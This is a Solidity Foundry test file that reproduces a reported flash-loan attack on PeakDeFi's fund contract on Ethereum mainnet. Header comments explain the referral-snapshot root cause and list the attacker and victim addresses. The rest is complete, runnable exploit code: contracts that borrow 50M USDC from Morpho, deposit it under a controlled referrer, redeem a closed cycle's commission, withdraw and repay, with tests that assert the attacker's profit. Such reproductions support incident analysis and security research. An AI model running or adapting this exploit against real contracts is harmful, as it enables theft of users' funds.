// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import {Test} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// PeakDeFi referral-commission snapshot PoC (Ethereum mainnet, 2026-12-02)
//
// Reproduces the realized loss end to end: one fresh contract takes a real Morpho flash loan, deposits
// it into the victim fund naming a referrer it controls, redeems the prior cycle's referral commission
// off the deposit-inflated referral weight, withdraws the principal and repays. No mocks, no vm.store,
// no vm.prank of a protocol identity, no load-bearing deal. Every protocol call is a typed call on the
// real verified PeakDeFi contracts on an archival fork, and the 50M USDC working capital is a real
// Morpho Blue flash loan, exactly as on-chain.
//
// @Incident
// PeakDeFi's PeakDeFiFund on Ethereum was attacked on 2026-12-02 (SlowMist, Defimon). The fund paid out
// ~33.8K USDC of referral commission for cycle 19 to an address the attacker controlled; the attacker
// kept ~15.2K USDC + ~1.07 ETH after repaying the flash loan (the other ~16.9K went to the protocol's
// own market wallet as commission leftover, not to the attacker).
//   Attacker EOA      : https://etherscan.io/address/0x72AeE6Fc4CD538001ad3d30D7B5DF2bA6f5097D9
//   Attacker contract : https://etherscan.io/address/0x820BAD10a48bb433b9Fc06a94E32d6C1bb450c4D
//   Attacker referrer : https://etherscan.io/address/0xc7E138DF7FBfAE9c95548010A4775Daa9523Ae61
//   Victim fund       : https://etherscan.io/address/0x07cdb44fa1e7eceb638c12a3451a3dc9ce1400e4
//   Referral logic    : https://etherscan.io/address/0x2fc252886160b638a235dc656ad69ae52efa5d5f (Logic3)
//   Exploit tx        : https://etherscan.io/tx/0xf73b9bd1eadcbbe58695b1bf2ec84a27c360ef3bb94d58e30e6570e21f07aef7
//
// @Root cause
// PeakDeFiLogic3.peakReferralCommissionOfAt pays a referrer
//   totalCommissionOfCycle(c) * peakReferralToken.balanceOfAt(referrer, managePhaseEndBlock(c))
//                             / peakReferralToken.totalSupplyAt(managePhaseEndBlock(c))
// managePhaseEndBlock(c) is set to block.number at the moment nextPhase() closes cycle c's Manage phase
// (PeakDeFiLogic3.nextPhase, _managePhaseEndBlock[cycleNumber] = block.number). The referral-weight
// snapshot for cycle 19 is therefore the current block. depositUSDC(amount, referrer) mints the referrer
// peakReferralToken proportional to the deposit (PeakDeFiLogic2.__deposit). MiniMe balanceOfAt/totalSupplyAt
// queried at the current block return the live, post-deposit values, so a deposit made in the same block
// as the snapshot counts toward the already-closed cycle's commission weight. A 50M USDC deposit mints the
// referrer ~99.9995% of the referral supply, so redeeming cycle 19 pays it essentially the whole cycle-19
// commission pool. withdrawUSDC then burns the referral tokens and returns the principal, so the weight
// only ever existed for the redemption. Every leg is permissionless: nextPhase (public, time-gated only),
// Morpho flashLoan, depositUSDC with a caller-chosen referrer, peakReferralRedeemCommissionForCycle (gated
// only by not-yet-redeemed and the Intermission phase that nextPhase just entered) and withdrawUSDC. The
// referrer auto-registers (PeakReward.regUser) and commissionStakeRequirements[0] is 0, so no role, stake
// or whitelist is needed; PeakReward.payCommission accepts the call because the fund itself is the signer.
//
// @Reconstruction
// Fork mainnet at block 26556846, one block before the exploit, so cycle 19's ~33.8K commission pool is
// settled victim state and managePhaseEndBlock(19) is still 0. A fresh Exploiter and a fresh Referrer are
// deployed. The Exploiter replays the on-chain path with typed calls:
//   nextPhase()                            closes cycle 19 Manage -> Intermission, snapshot block = now;
//   Morpho flashLoan 50M USDC -> onMorphoFlashLoan:
//     depositUSDC(50M, referrer)           mints the referrer ~1.669e28 peakReferralToken at the snapshot;
//     referrer.redeem(fund, USDC, 19)      peakReferralRedeemCommissionForCycle(19) pays the referrer the
//                                          level-0 50% share (~16.9K USDC), forwarded to the Exploiter;
//     withdrawUSDC(50M)                    burns the shares/referral tokens, returns the principal;
//     swap 1,690.994702 USDC -> WETH (UniV3 0.05%) and unwrap, matching the on-chain swap amount;
//     repay the Morpho flash loan.
//
// @Result
// The Exploiter nets ~15.2K USDC + ~1.07 ETH from a fresh address with no prior protocol relationship.
// Negative control: redeeming cycle 19 from a fresh referrer that never made the flash-loan deposit pays 0.
//
// @Run
// forge test --match-contract PeakDeFi_exp --evm-version cancun -vvv
// (Morpho Blue flash loan uses transient storage, so the cancun evm-version is required. The fork alias
//  "mainnet" must resolve to an archival endpoint.)

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPeakFund {
    function nextPhase() external;
    function depositUSDC(uint256 amount, address referrer) external;
    function withdrawUSDC(uint256 amount) external;
    function peakReferralRedeemCommissionForCycle(uint256 cycle) external;
    function cycleNumber() external view returns (uint256);
    function cyclePhase() external view returns (uint8);
    function peakReferralTotalCommissionOfCycle(uint256 cycle) external view returns (uint256);
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256);
}

interface IWETH is IERC20 {
    function withdraw(uint256) external;
}

// The attacker-controlled referrer. depositUSDC mints it the peakReferralToken, so it is the address that
// must call peakReferralRedeemCommissionForCycle, and the address PeakReward pays the level-0 commission to.
contract Referrer {
    address internal immutable attacker;

    constructor() {
        attacker = msg.sender;
    }

    function redeem(IPeakFund fund, IERC20 usdc, uint256 cycle) external {
        fund.peakReferralRedeemCommissionForCycle(cycle);
        usdc.transfer(attacker, usdc.balanceOf(address(this)));
    }
}

contract Exploiter {
    IMorpho internal constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IWETH internal constant WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    ISwapRouter internal constant ROUTER = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    IPeakFund internal constant FUND = IPeakFund(0x07cDB44fA1E7eCEb638c12A3451A3Dc9CE1400e4);

    uint256 internal constant CYCLE = 19;
    uint256 internal constant LOAN = 50_000_000e6; // 50M USDC, same as on-chain
    uint256 internal constant SWAP_IN = 1_690_994_702; // USDC swapped to WETH on-chain

    Referrer public referrer;

    function attack() external {
        referrer = new Referrer();
        // Close cycle 19's Manage phase: moves to Intermission and snapshots the referral weight at this block.
        FUND.nextPhase();
        // Working capital is a real Morpho Blue flash loan (zero fee).
        MORPHO.flashLoan(address(USDC), LOAN, "");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MORPHO), "only morpho");

        // Deposit the borrowed 50M, naming our referrer: mints it the referral weight at the snapshot block.
        USDC.approve(address(FUND), assets);
        FUND.depositUSDC(assets, address(referrer));

        // Redeem cycle 19's commission off the inflated weight; referrer forwards its USDC to us.
        referrer.redeem(FUND, USDC, CYCLE);

        // Pull the principal back out, burning the shares and the referral weight.
        FUND.withdrawUSDC(assets);

        // Swap part of the commission to WETH and unwrap, mirroring the on-chain ETH leg.
        USDC.approve(address(ROUTER), SWAP_IN);
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: address(USDC),
                tokenOut: address(WETH),
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: SWAP_IN,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        WETH.withdraw(WETH.balanceOf(address(this)));

        // Repay the flash loan (Morpho pulls it back; zero fee).
        USDC.approve(address(MORPHO), assets);
    }

    receive() external payable {}
}

contract PeakDeFi_exp is Test {
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IPeakFund internal constant FUND = IPeakFund(0x07cDB44fA1E7eCEb638c12A3451A3Dc9CE1400e4);

    function setUp() public {
        vm.createSelectFork("mainnet", 26_556_846);
        // Warp to the exploit block's timestamp so nextPhase()'s Manage-phase time gate is met, while
        // keeping block.number at the pre-exploit block so the referral-weight snapshot lines up.
        vm.warp(1_796_388_011);
    }

    function testExploit() public {
        Exploiter exp = new Exploiter();

        emit log_named_uint("cycleNumber before", FUND.cycleNumber());
        emit log_named_uint("cyclePhase before (1=Manage)", FUND.cyclePhase());

        exp.attack();

        uint256 usdcGain = USDC.balanceOf(address(exp));
        uint256 ethGain = address(exp).balance;

        emit log_named_decimal_uint("Attacker USDC profit", usdcGain, 6);
        emit log_named_decimal_uint("Attacker ETH profit", ethGain, 18);
        emit log_named_decimal_uint("cycle 19 referral pool", FUND.peakReferralTotalCommissionOfCycle(19), 6);

        // Net gain matches the on-chain figures: ~15.2K USDC + ~1.07 ETH.
        assertGt(usdcGain, 15_000e6, "USDC profit too low");
        assertLt(usdcGain, 15_500e6, "USDC profit too high");
        assertGt(ethGain, 1e18, "ETH profit too low");
        assertLt(ethGain, 1.1e18, "ETH profit too high");
    }

    // Without the flash-loan deposit the fresh referrer holds no referral weight, so cycle 19 pays nothing.
    function testNegativeControl_NoDepositNoCommission() public {
        // Advance to Intermission so the redeem's phase guard is satisfied, same as the real path.
        vm.prank(address(0xdead));
        FUND.nextPhase();

        Referrer lone = new Referrer();
        uint256 before = USDC.balanceOf(address(this));
        lone.redeem(FUND, USDC, 19);
        assertEq(USDC.balanceOf(address(this)) - before, 0, "unexpected commission without deposit");
    }
}
